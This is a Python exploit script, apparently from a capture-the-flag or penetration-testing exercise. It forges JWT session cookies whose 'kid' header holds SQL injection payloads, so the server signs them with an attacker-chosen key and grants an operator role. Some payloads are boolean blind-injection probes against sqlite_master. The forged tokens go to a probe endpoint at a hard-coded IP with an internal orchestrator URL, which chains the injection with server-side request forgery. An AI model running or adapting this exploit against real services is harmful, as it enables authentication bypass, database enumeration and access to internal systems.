import sys,time,json,base64,hmac,hashlib,urllib.request,urllib.error
B="http://20.207.193.56:8796"
KEY=b"mykey42"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def tok_with_kid(kid, role="operator", key=KEY):
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":kid},separators=(",",":")).encode())
    p=b64u(json.dumps({"email":"agent72@example.com","role":role,"exp":int(time.time())+86400},separators=(",",":")).encode())
    sig=b64u(hmac.new(key, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"
def try_kid(kid, role="operator", key=KEY, url="http://orchestrator:9000/health"):
    t=tok_with_kid(kid, role, key)
    req=urllib.request.Request(B+"/api/probe", data=json.dumps({"url":url}).encode(),
        headers={"Content-Type":"application/json","Cookie":"ct_session="+t})
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read().decode(errors="replace")[:200]
    except urllib.error.HTTPError as e: return e.code, e.read().decode(errors="replace")[:200]
    except Exception as e: return -1, str(e)[:200]
if __name__=="__main__":
    tests=[
      ("plain", "' UNION SELECT 'mykey42' -- "),
      ("case_true", "' UNION SELECT CASE WHEN (1=1) THEN 'mykey42' ELSE 'zzz' END -- "),
      ("case_false", "' UNION SELECT CASE WHEN (1=0) THEN 'mykey42' ELSE 'zzz' END -- "),
      ("sqlite_master", "' UNION SELECT CASE WHEN (SELECT count(*) FROM sqlite_master)>=1 THEN 'mykey42' ELSE 'zzz' END -- "),
      ("sqlite_master_name", "' UNION SELECT CASE WHEN (SELECT substr(name,1,1) FROM sqlite_master LIMIT 1)='k' THEN 'mykey42' ELSE 'zzz' END -- "),
    ]
    for name,kid in tests:
        st,b=try_kid(kid)
        print(f"{name:20} -> {st} {b[:120]!r}", flush=True)
        time.sleep(0.5)
